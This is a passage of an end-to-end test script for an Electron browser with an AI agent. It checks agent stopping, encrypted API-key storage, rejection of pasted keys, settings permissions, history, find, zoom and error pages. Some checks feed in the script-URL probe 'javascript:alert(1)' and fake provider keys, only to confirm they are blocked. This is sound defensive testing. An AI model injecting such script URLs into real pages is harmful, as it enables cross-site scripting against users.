  r = await run3; let took = Date.now() - t0;
  check('stop button ends the run within 1 s', r && r.error === 'stopped' && took < 1000, { r, took });
  check('last log line is "stopped"', await until(() => S(`document.querySelector('#agentLog li:last-child')?.textContent === 'Stopped'`)),
    await S(`[...document.querySelectorAll('#agentLog li')].map(l => l.textContent).concat(document.querySelector('#agentOut')?.textContent || '')`));
  check('#stop hidden after the run', await until(() => S(`document.querySelector('#stop').hidden`)));
  r = await S(`dot.agent.ask('again')`); check('next ask is not busy', r.ok === true, r);
  const run4 = S(`run('/do y')`);
  await until(() => S(`!document.querySelector('#stop').hidden`));
  t0 = Date.now(); shell.sendInputEvent({ type: 'keyDown', keyCode: 'Escape' }); shell.sendInputEvent({ type: 'keyUp', keyCode: 'Escape' });
  r = await run4; took = Date.now() - t0;
  check('Esc while busy stops the run', r && r.error === 'stopped' && took < 1000, { r, took });
  check('panel stays open after an Esc stop', await S(`!document.querySelector('#agent').hidden`));
  await S(`closePanel()`);
  agent.setProvider(agent.providers.anthropic);
  check('overlay closed after the agent checks', await until(() => shellH() === 81));

  // --- "/" in the home tab focuses the command box
  await S(`dot.tabs.activate(1)`); await sleep(200);
  home.sendInputEvent({ type: 'keyDown', keyCode: '/' }); home.sendInputEvent({ type: 'char', keyCode: '/' });
  const slash = await until(() => S(`document.activeElement.id==='cmd' && document.querySelector('#cmd').value==='/' && !document.querySelector('#menu').hidden && [...document.querySelectorAll('#menu li .c')].map(n=>n.textContent)`));
  check('"/" in home opens command menu', slash, slash);
  await S(`(()=>{const c=document.querySelector('#cmd');c.dispatchEvent(new KeyboardEvent('keydown',{key:'Escape',bubbles:true}))})()`);
  check('Esc closes menu + overlay', await until(async () => await S(`document.querySelector('#menu').hidden`) && shellH() === 81));

  // --- shell command box: exact home command and /home from a web tab
  await S(`dot.tabs.activate(2)`); await sleep(150);
  await S(`run('/time day')`);
  check('/time day from web tab switches to home', await until(() => S(`document.querySelector('.tab:not(.leaving)[aria-selected=true] .t').textContent==='Home' && document.querySelector('#cmd').placeholder`)), await S(`document.querySelector('#cmd').placeholder`));
  r = await S(`dot.home.state()`); check('time now day', r.ok && r.state.time === 'day', r.state && r.state.time);

  // --- closing every tab leaves a fresh home tab
  await S(`dot.tabs.close(2)`); await S(`dot.tabs.close(1)`);
  check('closing last tab opens home', await until(() => S(`document.querySelectorAll('.tab:not(.leaving)').length===1 && document.querySelector('.tab:not(.leaving) .t').textContent==='Home'`)));

  // --- stored API key: real safeStorage into the throwaway profile's keys.bin; ask is never called meanwhile. Test modes
  // run with Chromium's mock keychain, so neither this nor cookie encryption ever touches the owner's real Keychain.
  check('test modes never touch the real Keychain (mock keychain)', app.commandLine.hasSwitch('use-mock-keychain'));
  const KEY = 'sk-ant-test-' + 'k'.repeat(28), keyFile = path.join(app.getPath('userData'), 'keys.bin'), keyResults = [];
  const K = async js => { const x = await S(js); keyResults.push(x); return x; };
  // the settings page is open during the key checks: it must never hold the key (14.7)
  r = await S(`dot.settings.open()`); const setId = r.id;
  check('settings:open gives a dot://settings tab', r.ok && !!await until(() => {
    const t = tabs.list().tabs.find(x => x.id === setId); return t && t.url === 'dot://settings' && t.internal === 'settings' && t.title === 'Settings';
  }), r);
  const SW = tabs.wcOf(setId);
  check('settings page gets dotInternal', await until(() => SW.executeJavaScript(`typeof dotInternal === 'object' && !!document.querySelector('#keyState')`)));
  r = await K(`dot.keys.status()`); check('keys:status starts unset', r.ok && r.set === false, r);
  r = await K(`dot.keys.set('short')`); check('keys:set short is bad-input', r.error === 'bad-input', r);
  r = await K(`dot.keys.set(${JSON.stringify(KEY)})`); check('keys:set stores a 40-char key', r.ok && r.set === true, { ok: r.ok, set: r.set, error: r.error });
  check('agent.hasKey() after keys:set', agent.hasKey() === true);
  const seenBySettings = await SW.executeJavaScript(`dotInternal.keys.status().then(s => JSON.stringify(s) + document.documentElement.outerHTML
    + [...document.querySelectorAll('input')].map(i => i.value).join('|'))`);
  keyResults.push(seenBySettings);
  check('settings page knows only "set" (and its scope), never the key', seenBySettings.startsWith('{"ok":true,"set":true,"scope":"shared"}') && !seenBySettings.includes(KEY));
  const bin = fs.existsSync(keyFile) ? fs.readFileSync(keyFile) : null;
  check('keys.bin is owner-only and encrypted', !!bin && (fs.statSync(keyFile).mode & 0o777) === 0o600 && !bin.includes(KEY) && !bin.includes('sk-ant-'));
  r = await K(`dot.keys.status()`); check('keys:status says set', r.ok && r.set === true, r);
  r = await K(`dot.keys.clear()`); check('keys:clear unsets and removes the file', r.ok && r.set === false && !fs.existsSync(keyFile), r);
  check('agent.hasKey() false after clear', agent.hasKey() === false);
  check('no keys result ever holds the key', !JSON.stringify(keyResults).includes(KEY));

  // --- a pasted key is never a search, an address or a prompt
  const FAKE = `'sk-ant-' + 'a'.repeat(30)`;
  r = await S(`dot.nav.go(${FAKE})`); check('nav:go rejects key-in-text', r.error === 'key-in-text', r);
  r = await S(`dot.agent.ask(${FAKE})`); check('agent:ask rejects key-in-text', r.error === 'key-in-text', r);
  r = await S(`dot.tabs.new(${FAKE})`); check('tabs:new rejects key-in-text', r.error === 'key-in-text', r);
  const others = ['gsk_' + 'a'.repeat(30), 'xai-' + 'b'.repeat(30), 'AIza' + 'c'.repeat(35), 'pplx-' + 'd'.repeat(30), 'fw_' + 'e'.repeat(30), 'hf_' + 'f'.repeat(30)];
  const otherKeys = await S(`Promise.all(${JSON.stringify(others)}.map(k => dot.nav.go('my key ' + k).then(r => r.error)))`);
  check('other providers\' keys are never a search either', otherKeys.every(e => e === 'key-in-text'), otherKeys);
  check('the shell spots the same keys as main', await S(`KEYISH.source`) === require(APP + '/history.js').KEYISH.source);
  await S(`run(${FAKE})`);
  check('shell guard: echo only, no panel', await S(`document.querySelector('#cmd').placeholder === 'That looks like an API key · use /key' && document.querySelector('#agent').hidden`));
  await S(`run('/key')`);
  check('/key shows a password field', await until(() => S(`(k => !k.hidden && k.type === 'password' && document.activeElement === k && document.querySelector('#cmd').hidden)(document.querySelector('#key'))`)));
  await S(`document.querySelector('#key').value = 'typed-but-cancelled'`);
  shell.sendInputEvent({ type: 'keyDown', keyCode: 'Escape' }); shell.sendInputEvent({ type: 'keyUp', keyCode: 'Escape' });
  check('Esc hides /key and clears it', await until(() => S(`(k => k.hidden && k.value === '' && !document.querySelector('#cmd').hidden)(document.querySelector('#key'))`)));
  check('/key never opened the overlay', !!await until(() => shellH() === 81));

  // --- session.js on its own (temp folder)
  const tabSession = require(APP + '/session.js');
  const sdir = fs.mkdtempSync(path.join(os.tmpdir(), 'dot-e2e-session-')), sfile = path.join(sdir, 'session.json');
  try {
    tabSession.save(sdir, { activeId: 2, tabs: [{ id: 1, url: 'dot://home' }, { id: 2, url: BASE + '/' }] });
    check('session round trip', JSON.stringify(tabSession.load(sdir)) === JSON.stringify([{ url: tabs.HOME_URL, active: false }, { url: BASE + '/', active: true }]));
    fs.writeFileSync(sfile, '{"v":1,"tabs":[');
    check('corrupt session gives []', tabSession.load(sdir).length === 0);
    fs.writeFileSync(sfile, JSON.stringify({ v: 1, tabs: [{ url: 'javascript:alert(1)', active: true }, { url: BASE + '/' }] }));
    const l = tabSession.load(sdir);
    check('javascript: dropped, home inserted first', l.length === 2 && l[0].url === tabs.HOME_URL && l[0].active && l[1].url === BASE + '/', l);
  } finally { fs.rmSync(sdir, { recursive: true, force: true }); }


  // ======================= pass 3 (ARCHITECTURE.md 14.13), all in the throwaway profile =======================
  const history = require(APP + '/history.js'), navExtras = require(APP + '/nav-extras.js');
  const settings = require(APP + '/settings-store.js'), spaces = require(APP + '/spaces.js');
  const ORIGIN = BASE, userData = app.getPath('userData'), dlDir = app.getPath('downloads');
  const stateOf = id => tabs.list().tabs.find(t => t.id === id);   // current space only
  const loaded = id => until(() => { const w = tabs.wcOf(id); return !!w && !w.isLoading() && w.getURL(); }, 10000);
  const W = id => tabs.wcOf(id);
  /** Calls a registered IPC handler as if `sender` (a WebContents) had sent it: proves the sender rules in main.handle. */
  const invoke = (channel, sender, payload = {}) => ipcMain._invokeHandlers.get(channel)({ sender, senderFrame: sender.mainFrame }, payload);
  const esc = () => { shell.sendInputEvent({ type: 'keyDown', keyCode: 'Escape' }); shell.sendInputEvent({ type: 'keyUp', keyCode: 'Escape' }); };
  const visible = sel => S(`(e => !!e && !e.hidden && e.getClientRects().length > 0)(document.querySelector(${JSON.stringify(sel)}))`);
  const readJson = f => { try { return JSON.parse(fs.readFileSync(path.join(pdir, f), 'utf8')); } catch { return null; } }; // the profile's own files
  const finish = () => {
    check('no uncaught main-process errors in the whole run', uncaught.length === 0, uncaught);
    server.close();
    const failed = results.filter(x => !x.ok).map(x => x.name);
    return process.stdout.write(JSON.stringify({ ok: !failed.length, passed: results.length - failed.length, failed }) + '\n', () => realExit(failed.length ? 1 : 0));
  };
  // Integrator shortcut: DOT_E2E_ONLY=<suite>[,<suite>] (wave5, w6tabs, ui, spaces, downloads, browse, chat, performance, quick, widget, mem, aiset, reasoning, sched, copy, steps, markdown, chattabs, chatui, wview, wcar, polish, dl, yescards, restyle, stuck, fill, restyle2, mention, google, wdesign, chatview) runs focused suites on the same fixtures; the full run stays the gate.
  const only = process.env.DOT_E2E_ONLY ? new Set(process.env.DOT_E2E_ONLY.replace('wave5', 'base,listen,image,voice').split(',')) : null;
  if (only) {
    if (process.env.DOT_E2E_PREDOCK) { await invoke('chat:toggle', shell, {}); await sleep(1500); } // reproduce the full run: chat dock loaded before the suites set their keys
    if (only.has('base')) try { await require(APP + '/test/e2eWave5Base.js')({ check, until, tabs, W, loaded, P0, invoke, base: BASE }); } catch (e) { check('Wave 5 Base checks ran to the end', false, e.stack); }
    if (only.has('listen')) try { await require(APP + '/test/e2eWave5Listen.js')({ check, until, tabs, W, loaded, P0, invoke, mainExports, base: BASE }); } catch (e) { check('Wave 5 Listen checks ran to the end', false, e.stack); }
    if (only.has('image')) try { await require(APP + '/test/e2eWave5Image.js')({ check, until, tabs, W, loaded, P0, S, mainExports, invoke }); } catch (e) { check('Wave 5 Image checks ran to the end', false, e.stack); }
    if (only.has('voice')) try { await require(APP + '/test/e2eWave5Voice.js')({ check, until, tabs, loaded, P0, mainExports, invoke }); } catch (e) { check('Wave 5 Voice checks ran to the end', false, e.stack); }
    if (only.has('w6tabs')) try { await require(APP + '/test/e2eW6Tabs.js')({ S, check, until, tabs, loaded, P0, mainExports, invoke }); } catch (e) { check('W6 Tabs checks ran to the end', false, e.stack); }
    if (only.has('ui')) try { await require(APP + '/test/e2eW6Ui.js')({ S, check, until, tabs, loaded, P0, mainExports, invoke }); } catch (e) { check('W6 UI checks ran to the end', false, e.stack); }
    if (only.has('spaces')) try { await require(APP + '/test/e2eW6Spaces.js')({ check, until, tabs, loaded, P0, mainExports, base: BASE }); } catch (e) { check('W6 Spaces checks ran to the end', false, e.stack); }
    if (only.has('downloads')) try { await require(APP + '/test/e2eW6Downloads.js')({ check, until, tabs, W, loaded, P0, S, invoke, mainExports }); } catch (e) { check('W6 Downloads checks ran to the end', false, e.stack); }
    if (only.has('browse')) try { await require(APP + '/test/e2eW6Browse.js')({ check, until, tabs, loaded, P0, mainExports, invoke }); } catch (e) { check('W6 Browse checks ran to the end', false, e.stack); }
    if (only.has('chat')) try { await require(APP + '/test/e2eW6Chat.js')({ S, check, until, loaded, P0, mainExports, invoke }); } catch (e) { check('W6 Chat checks ran to the end', false, e.stack); }
    if (only.has('performance')) try { await require(APP + '/test/e2eW6Performance.js')({ S, check, until, P0, mainExports }); } catch (e) { check('W6 Performance checks ran to the end', false, e.stack); }
    if (only.has('quick')) try { await require(APP + '/test/e2eW6QuickSettings.js')({ S, check, until, tabs, loaded, P0 }); } catch (e) { check('W6 Quick settings checks ran to the end', false, e.stack); }
    if (only.has('widget')) try { await require(APP + '/test/e2eW6Widget.js')({ S, check, until, tabs, loaded, P0, mainExports, invoke }); } catch (e) { check('W6 Widget checks ran to the end', false, e.stack); }
    if (only.has('mem')) try { await require(APP + '/test/e2eW6Mem.js')({ check, until, tabs, P0, mainExports, invoke }); } catch (e) { check('W6 Mem checks ran to the end', false, e.stack); }
    if (only.has('aiset')) try { await require(APP + '/test/e2eW6Aiset.js')({ check, until, tabs, loaded, P0, mainExports, invoke }); } catch (e) { check('W6 Aiset checks ran to the end', false, e.stack); }
    if (only.has('aiset') || only.has('reasoning')) try { await require(APP + '/test/e2eW6Reasoning.js')({ check, until, tabs, loaded, P0, mainExports, invoke }); } catch (e) { check('W6 reasoning checks ran to the end', false, e.stack); }
    if (only.has('sched')) try { await require(APP + '/test/e2eW6Sched.js')({ S, check, until, loaded, P0, mainExports, invoke }); } catch (e) { check('W6 Schedules checks ran to the end', false, e.stack); }
    if (only.has('sched')) try { await require(APP + '/test/e2eW6SchedPanel.js')({ S, check, until, loaded, P0, mainExports, invoke }); } catch (e) { check('W6 Schedules panel checks ran to the end', false, e.stack); }
    if (only.has('copy')) try { await require(APP + '/test/e2eW6Copy.js')({ check, until, tabs, loaded }); } catch (e) { check('W6 Copy checks ran to the end', false, e.stack); }
    if (only.has('steps')) try { await require(APP + '/test/e2eW6Steps.js')({ S, check, until, loaded, P0, mainExports, invoke }); } catch (e) { check('W6 Steps checks ran to the end', false, e.stack); }
    if (only.has('markdown')) try { await require(APP + '/test/e2eW6Markdown.js')({ S, check, until, P0, mainExports }); } catch (e) { check('W6 Markdown checks ran to the end', false, e.stack); }
    if (only.has('chattabs')) try { await require(APP + '/test/e2eW7ChatTabs.js')({ S, check, until, tabs, loaded, P0, mainExports, invoke }); } catch (e) { check('W7 Chat tabs checks ran to the end', false, e.stack); }
    if (only.has('chatui')) try { await require(APP + '/test/e2eW6ChatUi.js')({ check, until, tabs, loaded, P0, invoke, base: BASE }); } catch (e) { check('W6 Chat UI checks ran to the end', false, e.stack); }
    if (only.has('wview')) try { await require(APP + '/test/e2eW7Wview.js')({ S, check, until, tabs, loaded, P0, mainExports, invoke }); } catch (e) { check('W7 Wview checks ran to the end', false, e.stack); }
    if (only.has('wcar')) try { await require(APP + '/test/e2eW7Wcar.js')({ S, check, until, tabs, loaded, P0, mainExports, invoke }); } catch (e) { check('W7 Wcar checks ran to the end', false, e.stack); }
    if (only.has('fill')) try { await require(APP + '/test/e2eD3.js')({ check, until, sleep, P0, mainExports, invoke }); } catch (e) { check('pass D3 autofill checks ran to the end', false, e.stack); }
    if (only.has('polish')) try { await require(APP + '/test/e2eW7Polish.js')({ check, until, P0, mainExports }); } catch (e) { check('W7 Polish checks ran to the end', false, e.stack); }
    if (only.has('dl')) try { await require(APP + '/test/e2eW7Dl.js')({ S, check, until, tabs, loaded, P0, mainExports }); } catch (e) { check('W7 Downloads checks ran to the end', false, e.stack); }
    if (only.has('labclean')) try { await require(APP + '/test/e2eW7LabClean.js')({ check, until, tabs, loaded, P0, mainExports, invoke }); } catch (e) { check('W7 Lab cleanup checks ran to the end', false, e.stack); }
    if (only.has('yescards')) try { await require(APP + '/test/e2eW7YesCards.js')({ S, check, until, tabs, loaded, P0, mainExports, invoke }); } catch (e) { check('W7 Yes cards checks ran to the end', false, e.stack); }
    if (only.has('restyle')) try { await require(APP + '/test/e2eW7Restyle.js')({ S, check, until, tabs, loaded, P0, mainExports, invoke }); } catch (e) { check('W7 Restyle checks ran to the end', false, e.stack); }
    if (only.has('stuck')) try { await require(APP + '/test/e2eW7Stuck.js')({ S, check, until, tabs, loaded, P0, mainExports }); } catch (e) { check('W7 Stuck checks ran to the end', false, e.stack); }
    if (only.has('ctx')) try { await require(APP + '/test/e2eW8Ctx.js')({ S, check, until, loaded, P0, mainExports, invoke }); } catch (e) { check('W8 Ctx checks ran to the end', false, e.stack); }
    if (only.has('restyle2')) try { await require(APP + '/test/e2eW8Restyle.js')({ S, check, until, tabs, loaded, P0, mainExports, invoke }); } catch (e) { check('W8 Restyle checks ran to the end', false, e.stack); }
    if (only.has('tabsread')) try { await require(APP + '/test/e2eW8TabsRead.js')({ S, check, until, tabs, loaded, P0, mainExports, invoke }); } catch (e) { check('W8 Tabs read checks ran to the end', false, e.stack); }
    if (only.has('mention')) try { await require(APP + '/test/e2eW8Mention.js')({ S, check, until, tabs, loaded, P0, mainExports, invoke }); } catch (e) { check('W8 Mention checks ran to the end', false, e.stack); }
    if (only.has('google')) try { await require(APP + '/test/e2eW8Google.js')({ S, check, until, tabs, loaded, P0, mainExports, invoke }); } catch (e) { check('W8 Google checks ran to the end', false, e.stack); }
    if (only.has('wdesign')) try { await require(APP + '/test/e2eW8Widgets.js')({ S, check, until, tabs, loaded, P0, mainExports, invoke }); } catch (e) { check('W8 widget design checks ran to the end', false, e.stack); }
    if (only.has('chatview')) try { await require(APP + '/test/e2eW8ChatView.js')({ S, check, until, tabs, loaded, P0, mainExports, invoke }); } catch (e) { check('W8 Chatview checks ran to the end', false, e.stack); }
    return finish();
  }
  // Integrator shortcut: DOT_E2E_UNTIL=<E|5c|6|panels|w6> stops the full run right after that suite, with the shell console check; the full run stays the gate.
  const stopAt = mark => process.env.DOT_E2E_UNTIL === mark && (check('no shell console errors (CSP etc.)', !consoleMsgs.some(m => /refused|violat|error/i.test(m)), consoleMsgs), true);

  // --- settings page (14.7, 14.4): only it gets dotInternal; settings-only channels refuse the shell and web tabs
  check('the shell has no dotInternal', await S(`typeof dotInternal`) === 'undefined');
  const forbidden = [];
  for (const ch of ['settings:get', 'settings:set', 'permissions:list', 'privacy:clear']) forbidden.push((await invoke(ch, shell, { confirmed: true, history: true, spaces: 'all' })).error);
  check('settings-only channels are forbidden to the shell', forbidden.every(e => e === 'forbidden'), forbidden);
  check('Settings has fixed section navigation and one visible section', await SW.executeJavaScript(`document.querySelectorAll('#settingsSections button').length === 35 && document.querySelectorAll('main > section:not([hidden])').length === 1 && getComputedStyle(document.getElementById('settingsNavigation')).position === 'fixed'`));
  await S(`run('/settings ai')`);
  check('/settings expands its section', !!await until(() => SW.executeJavaScript(`document.querySelector('#s-ai .section-toggle').getAttribute('aria-expanded') === 'true'`)));
  await SW.executeJavaScript(`document.querySelector('#s-ai .section-toggle').click(); true`);
  await S(`dot.settings.open('ai')`);
  check('opening an unchanged deep link reveals its controls', !!await until(() => SW.executeJavaScript(`document.querySelector('#s-ai .section-toggle').getAttribute('aria-expanded') === 'true'`)));
  await SW.executeJavaScript(`document.querySelector('#settingsSearch').value = 'Passwords'; document.querySelector('#settingsSearch').dispatchEvent(new Event('input')); true`);
  check('Settings search reveals matching controls while typing', await SW.executeJavaScript(`document.querySelector('#s-vault .section-toggle').getAttribute('aria-expanded') === 'true'`));
  r = await SW.executeJavaScript(`dotInternal.settings.get()`);
  check('settings:get from the page', r.ok && r.settings.search.engine === 'duckduckgo' && JSON.stringify(r.spaces) === '[{"name":"home","label":"home"}]' && r.profile.id === P0.id && !('dir' in r.profile)
    && r.about.electron === process.versions.electron && typeof r.defaultsDownloadsDir === 'string', r.ok ? r.settings : r);
  await SW.executeJavaScript(`openSettingsSection('search'); document.querySelector('#engine-kagi').click()`);
  check('picking Kagi on the page changes the search engine', await until(() => settings.get('search').engine === 'kagi'
    && tabs.normalizeInput('dot art').url === 'https://kagi.com/search?q=dot%20art'));
  r = await SW.executeJavaScript(`dotInternal.settings.set('search', { engine: 'custom', custom: 'http://x.test/?q=%s' })`);
  check('a plain-http custom engine is refused', r.ok === false && r.error === 'bad-input', r);
  r = await SW.executeJavaScript(`dotInternal.settings.set('search', { engine: 'duckduckgo', custom: '' })`);
  check('engine back to DuckDuckGo', r.ok && tabs.normalizeInput('dot art').url.startsWith('https://duckduckgo.com/'), r);
  check('settings.json is the profile\'s own, owner-only', (fs.statSync(path.join(pdir, 'settings.json')).mode & 0o777) === 0o600 && !fs.existsSync(path.join(userData, 'settings.json')));
  r = await S(`dot.settings.open()`); check('settings reuses the open tab in this window', r.ok && r.id === setId, r);
  check('the agent never gets a settings page handle', tabs.pageFor(setId) === null);
  r = await S(`dot.nav.go(${JSON.stringify(BASE + '/next')})`);
  const N = await until(() => { const a = stateOf(tabs.activeId()); return a && a.url === BASE + '/next' && !a.internal && !a.loading && W(a.id).getURL() && a.id; });
  check('nav:go from settings opens a web tab and closes settings', r.ok && !!N && SW.isDestroyed() && !tabs.list().tabs.some(t => t.internal), r);

  r = await S(`dot.tabs.new(${JSON.stringify(BASE + '/')})`); const F = r.id; await loaded(F);
  check('a web tab has no dotInternal or dot', await W(F).executeJavaScript(`typeof dotInternal === 'undefined' && typeof dot === 'undefined'`));
  r = await invoke('settings:get', W(F)); check('a web tab calling settings:get is forbidden', r.error === 'forbidden', r);

  // --- history and omnibox (85): per profile, prefix before substring, more visits rank higher
  r = await S(`dot.history.search('')`);
  check('history: most recent first', r.ok && r.items.length >= 2 && r.items[0].url === BASE + '/', r.items && r.items.map(i => i.url));
  r = await S(`dot.history.search(${JSON.stringify('127.0.0.1:' + PORT + '/ne')})`);
  check('history: found by URL prefix', r.ok && r.items[0] && r.items[0].url === BASE + '/next', r.items);
  r = await S(`dot.history.search('fixture')`);
  check('history: found by title substring', r.ok && r.items.some(i => i.url === BASE + '/' && i.title === 'Fixture'), r.items);
  r = await S(`dot.history.search('127.0.0.1')`);
  const frOf = u => (history.of(P0)._entries.get(u) || {}).f || 0; // pass 5e: frecency (a bar visit counts 4, a link 1)
  check('history: more frecent pages rank first (visits typed in the bar count more)', r.ok && r.items.length >= 2
    && r.items.every((x, i) => !i || frOf(r.items[i - 1].url) >= frOf(x.url) - 0.01), r.items.map(x => [x.url, x.count, frOf(x.url)]));
  r = await S(`dot.omni.suggest(${JSON.stringify('127.0.0.1:' + PORT + '/ne')})`);
  check('omnibox: a typed path completes to the visited page, then the typed address', r.ok && r.items[0].complete === true && r.items[0].url.startsWith(BASE + '/next')
    && r.items[1].kind === 'url' && r.items[1].url === BASE + '/ne' && r.items.some(i => i.url === BASE + '/next'), r.items);
  r = await S(`dot.omni.suggest('fixture')`);
  check('omnibox: search first, the active tab as a plain row (never Switch to tab), no URL twice', r.ok && r.items[0].kind === 'search'
    && !r.items.some(i => i.kind === 'tab' && i.tabId === tabs.activeId()) && r.items.some(i => i.url === BASE + '/') && new Set(r.items.map(i => i.url)).size === r.items.length, r.items);
  r = await S(`dot.omni.suggest('/time')`); check('omnibox: "/" text gives []', r.ok && r.items.length === 0, r);
  r = await S(`dot.omni.suggest('sk-ant-' + 'a'.repeat(30))`); check('omnibox: a key is never suggested', r.error === 'key-in-text', r);
  shell.focus();
  await S(`(a => { a.focus(); a.value = 'fixture'; a.dispatchEvent(new Event('input')); return true; })(document.querySelector('#cmd'))`);
  const kinds = await until(() => S(`(l => l.length ? l.map(n => n.dataset.kind) : null)([...document.querySelectorAll('#suggest li[data-kind]')])`));
  check('omnibox list shows under the bar', !!kinds && kinds[0] === 'search' && kinds.length >= 2 && shellH() > 400, kinds);
  esc();
  check('Esc closes the suggestions and the overlay', await until(async () => await S(`document.querySelector('#suggest').hidden`) && shellH() === BAR_H));
  esc(); await S(`document.activeElement.blur(); true`);
  r = await S(`dot.omni.suggest('127.0')`);
  check('omnibox: text that starts a visited host completes to it, first', r.ok && !!r.items[0] && r.items[0].complete === true && r.items[0].url === BASE + '/', r.items);
  shell.focus();
  await S(`(a => { a.focus(); a.value = '127.0'; a.dispatchEvent(new InputEvent('input', { inputType: 'insertText' })); return true; })(document.querySelector('#cmd'))`);
  const host0 = BASE.replace('http://', '');
  check('the bar completes the site inline and highlights it, so Enter opens that site', !!await until(() => S(`(l => !!l && l.dataset.kind === 'url'
    && l.getAttribute('aria-selected') === 'true' && l.querySelector('.u').textContent === ${JSON.stringify(host0)}
    && (c => c.value === ${JSON.stringify(host0)} && c.selectionStart === 5 && c.selectionEnd === c.value.length)(document.querySelector('#cmd')))(document.querySelector('#suggest li'))`)));
  esc(); esc(); await S(`document.activeElement.blur(); true`);
  await until(() => shellH() === BAR_H);
  r = await S(`dot.history.delete(${JSON.stringify(BASE + '/next')})`);
  const afterDel = await S(`dot.history.search('/next')`);
  check('history:delete removes one URL', r.ok && afterDel.ok && !afterDel.items.some(i => i.url === BASE + '/next'), afterDel.items);

  // --- find in page (⌘F): row 2 swaps to the find field; counts come from found-in-page
  shell.focus(); shell.send('ui:focus', { target: 'find' });
  check('⌘F shows the find field in row 2', await until(async () => await visible('#find') && await S(`document.querySelector('#cmd').hidden`)));
  await S(`(f => { f.value = 'kumquat'; f.dispatchEvent(new Event('input')); return true; })(document.querySelector('#find'))`);
  const count = () => S(`document.querySelector('#findCount').textContent`);
  check('find counts the matches', await until(async () => await count() === '1/3'), await count());
  const enter = shift => S(`document.querySelector('#find').dispatchEvent(new KeyboardEvent('keydown', { key: 'Enter', shiftKey: ${shift}, bubbles: true })); true`);
  await enter(false); check('Enter goes to the next match', await until(async () => await count() === '2/3'), await count());
  await enter(true); check('Shift+Enter goes back', await until(async () => await count() === '1/3'), await count());
  r = await S(`dot.find.start('   ')`); check('find:start with blank text is bad-input', r.error === 'bad-input', r);
  esc();
  check('Esc leaves find, the command box returns, no overlay', await until(async () => !await visible('#find') && await visible('#cmd') && shellH() === BAR_H));

  check('closing Find clears its text highlight', await until(() => tabs.wcOf(F).executeJavaScript(`getSelection().toString() === ''`)));

  // --- zoom (⌘+ ⌘- ⌘0): per host, saved in zoom.json
  r = await S(`dot.zoom.set('in')`);
  check('zoom in steps to 110%', r.ok && r.zoom === 110 && stateOf(F).zoom === 110, r);
  check('the bar shows 110%', await until(() => S(`(z => !z.hidden && z.textContent === '110%')(document.querySelector('#zoom'))`)));
  check('zoom.json remembers the host', JSON.stringify((readJson('zoom.json') || {}).hosts) === '{"127.0.0.1":1.1}', readJson('zoom.json'));
  r = await S(`dot.zoom.set('sideways')`); check('zoom:set with a bad dir is bad-input', r.error === 'bad-input', r);
  await S(`document.querySelector('#zoom').click()`);
  check('clicking the badge resets to 100% and forgets the host', await until(() => stateOf(F).zoom === 100 && S(`document.querySelector('#zoom').hidden`))
    && JSON.stringify(readJson('zoom.json').hosts) === '{}');
  // local pages (home, error pages) share one Chromium zoom level: opening another home tab must not undo a zoomed home tab
  const homeT = (tabs.list().tabs.find(t => t.isHome) || { id: tabs.create() }).id;
  await S(`dot.tabs.activate(${homeT})`); await loaded(homeT);
  r = await S(`dot.zoom.set('in')`);
  const home2 = await S(`dot.tabs.new()`); await loaded(home2.id); await sleep(300);
  check('zooming a home tab survives another tab opening home', r.zoom === 110 && stateOf(homeT).zoom === 110, stateOf(homeT));
  tabs.close(home2.id); await S(`dot.tabs.activate(${homeT})`); await S(`dot.zoom.set('reset')`); await S(`dot.tabs.activate(${F})`);

  // --- after the address bar, the keyboard belongs to the page; the session is saved soon after every change
  const fw = W(F); let focused = 0;
  fw.focus = function () { focused++; return Object.getPrototypeOf(this).focus.call(this); };
  r = await S(`dot.nav.go(${JSON.stringify(BASE + '/')})`);
  check('nav:go hands the keyboard to the page', r.ok && focused > 0, focused);
  delete fw.focus; await loaded(F);
  r = await S(`dot.tabs.new(${JSON.stringify(BASE + '/next?saved-soon')})`);
  check('tabs are saved within 2 s of a change (a crash keeps them)', !!await until(() => fs.readFileSync(path.join(pdir, 'session.json'), 'utf8').includes('saved-soon'), 3000));
  tabs.close(r.id); await S(`dot.tabs.activate(${F})`);

  // --- reopen closed tab (⌘⇧T) and the page context menu's items
  r = await S(`dot.tabs.new(${JSON.stringify(BASE + '/next?reopen')})`); await loaded(r.id); await S(`dot.tabs.close(${r.id})`);
  const R = navExtras.reopen(P0);
  check('⌘⇧T reopens the closed tab in its space', R && R !== r.id && tabs.activeId() === R && tabs.spaceOf(R) === 'home'
    && !!await until(() => stateOf(R) && stateOf(R).url === BASE + '/next?reopen'));
  tabs.close(R);
  const labels = p => navExtras.contextMenuItems(F, p, P0).map(i => i.type === 'separator' ? '-' : i.label);
  const allApply = { linkURL: BASE + '/next', mediaType: 'image', srcURL: BASE + '/i.png', isEditable: true, editFlags: { canCopy: true, canPaste: true }, x: 1, y: 1 };
  const codes = require(APP + '/twofactor').menuItems(F, allApply, P0).map(i => i.label); // Phase C: only with a saved login (and code) for this site
  check('context menu: every item when all apply, in order (Print only on the plain page menu)', JSON.stringify(labels(allApply)) === JSON.stringify(['Open link in new tab', 'Peek link', 'Copy link', '-', 'Save image', 'Image tools', 'Copy', 'Paste', ...codes, 'Capture to inbox', 'Rewrite with AI', '-', 'Inspect element']), labels(allApply));
  check('context menu: on plain page space only Print, Save as PDF and Inspect element', JSON.stringify(labels({ x: 1, y: 1, editFlags: {} })) === '["Print…","Save as PDF…","-","Inspect element"]'); // pass D1
  check('context menu: no "open" for a javascript: link', !labels({ linkURL: 'javascript:alert(1)', editFlags: {} }).includes('Open link in new tab'));

  // --- error pages (14.4): failed, retry with ⌘R, dns, cert (no way past), offline, crash
  r = await S(`dot.tabs.new(${JSON.stringify(BASE + '/next?e')})`); const E = r.id; await loaded(E);
  const dead = await freePort(), DEAD = `http://127.0.0.1:${dead}/`;
  const entries = () => W(E).navigationHistory.getAllEntries().map(x => x.url);
  const page = () => W(E).executeJavaScript(`['what', 'where'].map(id => document.getElementById(id).textContent).concat(!document.getElementById('retry').hidden, !document.getElementById('back').hidden)`);
  await S(`dot.nav.go(${JSON.stringify(DEAD)})`);
  check('closed port shows the "failed" error page', !!await until(() => { const t = stateOf(E); return t && t.error === 'failed' && t.url === DEAD && !t.loading; }), stateOf(E));
  let pg = await until(() => page());
  check('failed page: host, net error, try again and go back', JSON.stringify(pg) === JSON.stringify([`127.0.0.1:${dead} didn't load`, 'ERR_CONNECTION_REFUSED', true, true]), pg);
  check('the failed URL leaves no blank back entry', entries().length === 2 && entries()[0] === BASE + '/next?e', entries());
  const failedLoads = () => W(E).navigationHistory.getAllEntries().length;
  let navs = 0; W(E).on('did-navigate', () => navs++);
  await S(`dot.nav.reload()`);
